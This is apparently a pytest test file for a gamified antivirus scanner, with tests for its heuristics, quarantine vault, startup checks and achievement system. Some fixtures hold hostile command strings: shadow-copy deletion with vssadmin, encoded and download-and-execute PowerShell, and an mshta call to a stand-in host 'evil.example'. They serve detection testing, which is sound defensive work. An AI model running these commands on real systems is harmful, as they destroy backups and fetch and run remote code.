import hashlib
import time
from pathlib import Path

from yungav.config import Settings
from yungav.game import Profile, level_for_xp, xp_for_level
from yungav.heuristics import _EICAR
from yungav.quarantine import Vault
from yungav.scanner import Engine, ScanJob
from yungav.signatures import ClamAV, HashDB
from yungav.system import judge_command


def engine():
    return Engine(Settings(), HashDB(), ClamAV())


def names(dets):
    return {d.name for d in dets}


def test_eicar_is_one_low_enemy(tmp_path):
    f = tmp_path / "eicar.com"
    f.write_bytes(_EICAR)
    dets = engine().scan_file(f)
    assert len(dets) == 1 and dets[0].name == "EICAR-Test-File" and dets[0].severity == "low"


def test_clean_file_passes(tmp_path):
    f = tmp_path / "notes.txt"
    f.write_text("buy milk")
    assert engine().scan_file(f) == []


def test_double_extension_and_rtlo(tmp_path):
    a = tmp_path / "invoice.pdf.exe"
    a.write_bytes(b"MZ")
    b = tmp_path / "photo\u202egpj.exe"
    b.write_bytes(b"MZ")
    assert "Heuristic.DoubleExtension" in names(engine().scan_file(a))
    assert "Heuristic.RTLOSpoof" in names(engine().scan_file(b))


def test_disguised_exe(tmp_path):
    f = tmp_path / "cat.jpg"
    f.write_bytes(b"MZ\x90\x00" + b"\x00" * 100)
    d = engine().scan_file(f)
    assert d[0].name == "Heuristic.DisguisedExecutable" and d[0].severity == "high"


def test_malicious_script(tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("powershell -enc " + "A" * 50 + "\nvssadmin delete shadows /all /quiet")
    d = engine().scan_file(f)
    assert d[0].severity == "critical"


def test_harmless_script(tmp_path):
    f = tmp_path / "hello.ps1"
    f.write_text("Write-Host 'hi'")
    assert engine().scan_file(f) == []


def test_weak_script_tricks_are_low_until_combined(tmp_path):
    a = tmp_path / "a.ps1"
    a.write_text("Invoke-WebRequest https://example.com/x.zip -OutFile x.zip")
    assert engine().scan_file(a)[0].severity == "low"
    b = tmp_path / "b.ps1"
    b.write_text("iwr https://example.com/x.ps1 | out-file x.ps1\niex($s)")
    assert engine().scan_file(b)[0].severity == "high"


def test_hash_db(tmp_path):
    f = tmp_path / "bad.bin"
    f.write_bytes(b"pretend malware")
    e = engine()
    assert e.scan_file(f) == []
    e.hashdb.add([hashlib.sha256(b"pretend malware").hexdigest()])
    assert e.scan_file(f)[0].name == "Hash.KnownMalware"
    assert len(HashDB()) == 1  # persisted


def test_exclusions(tmp_path):
    f = tmp_path / "invoice.pdf.exe"
    f.write_bytes(b"MZ")
    e = engine()
    e.settings.update({"exclusions": [str(tmp_path)]})
    assert e.scan_file(f) == []


def test_exclusion_is_folder_bound(tmp_path):
    (tmp_path / "keep").mkdir()
    (tmp_path / "keep2").mkdir()
    a = tmp_path / "keep" / "invoice.pdf.exe"
    b = tmp_path / "keep2" / "invoice.pdf.exe"
    a.write_bytes(b"MZ")
    b.write_bytes(b"MZ")
    e = engine()
    e.settings.update({"exclusions": [str(tmp_path / "keep")]})
    assert e.scan_file(a) == [] and e.scan_file(b) != []


def test_dash_e_inside_word_is_not_encoded_powershell(tmp_path):
    f = tmp_path / "build.bat"
    f.write_text("echo some-e " + "a" * 50)
    assert engine().scan_file(f) == []


def test_clamav_output_parsing():
    out = "C:\\a\\b.exe: Win.Trojan.Agent-123 FOUND\nC:\\x.txt: Eicar-Signature FOUND\nok line"
    d = ClamAV.parse(out)
    assert [(x.path, x.severity) for x in d] == [("C:\\a\\b.exe", "critical"), ("C:\\x.txt", "low")]


def test_vault_roundtrip(tmp_path):
    f = tmp_path / "evil.exe"
    data = b"MZ" + bytes(range(256)) * 10
    f.write_bytes(data)
    v = Vault(tmp_path / "vault")
    item = v.quarantine(str(f), {"name": "T", "severity": "high"})
    assert not f.exists()
    assert (tmp_path / "vault" / f"{item['id']}.vault").read_bytes() != data  # scrambled
    assert Vault(tmp_path / "vault").list()[0]["id"] == item["id"]  # index persisted
    v.restore(item["id"])
    assert f.read_bytes() == data and v.list() == []


def test_vault_purge(tmp_path):
    f = tmp_path / "a"
    f.write_bytes(b"x")
    v = Vault(tmp_path / "vault")
    item = v.quarantine(str(f), {})
    v.items[item["id"]]["time"] = time.time() - 30 * 86400
    assert v.purge_expired(14) == 1 and v.list() == []


def test_scan_job(tmp_path):
    (tmp_path / "sub").mkdir()
    (tmp_path / "sub" / "a.pdf.exe").write_bytes(b"MZ")
    (tmp_path / "ok.txt").write_text("fine")
    events = []
    job = ScanJob(engine(), "custom", [tmp_path], lambda k, d: events.append((k, d)), use_clamav=False).start()
    job.thread.join(10)
    kinds = [k for k, _ in events]
    assert kinds[0] == "scan_started" and kinds[-1] == "scan_finished"
    assert events[-1][1]["files"] == 2 and events[-1][1]["threats"] == 1


def test_startup_judgement():
    assert judge_command(r"powershell.exe -w hidden -enc " + "Q" * 60)[0] == "high"
    assert judge_command(r"mshta.exe http://evil.example/x.hta")[0] == "high"
    assert judge_command(r"C:\Users\me\AppData\Local\Temp\upd.exe /silent")[0] == "medium"
    assert judge_command(r'"C:\Program Files\Spotify\Spotify.exe" --autostart') is None


def test_game_progression():
    assert level_for_xp(0) == 1 and level_for_xp(xp_for_level(2)) == 2
    p = Profile()
    r = p.award("kill", xp=400, severity="critical", reaction_seconds=1.2)
    assert r["xp_gained"] == 600  # 1.5x quick-draw combo
    ids = {a["id"] for a in r["achievements"]}
    assert {"first_blood", "quick_draw", "daemon_slayer"} <= ids
    r = p.award("scan_finished", kind="full", files=500, threats=0)
    assert {"first_mission", "full_sweep", "clean_run"} <= {a["id"] for a in r["achievements"]}
    assert Profile().snapshot()["kills"] == 1  # persisted


def test_system_checks_report_counts(tmp_path, monkeypatch):
    from yungav import system

    monkeypatch.setattr(system, "startup_entries", lambda: [
        {"kind": "registry", "hive": "HKCU", "key": "Run", "value": "Good", "command": r'"C:\Program Files\Good\good.exe"'},
        {"kind": "registry", "hive": "HKCU", "key": "Run", "value": "Bad", "command": r"C:\Users\me\AppData\Local\Temp\x.exe"},
    ])
    dets, n = system.audit_startup(engine())
    assert n == 2 and [d.name for d in dets] == ["Startup.Bad"]
    dets, n = system.sweep_processes(engine())
    assert n >= 1  # at least this test's own Python process
    events = []
    job = ScanJob(engine(), "startup", [], lambda k, d: events.append((k, d)),
                  [lambda: system.audit_startup(engine())], use_clamav=False).start()
    job.thread.join(10)
    assert events[-1][1]["files"] == 2 and events[-1][1]["threats"] == 1
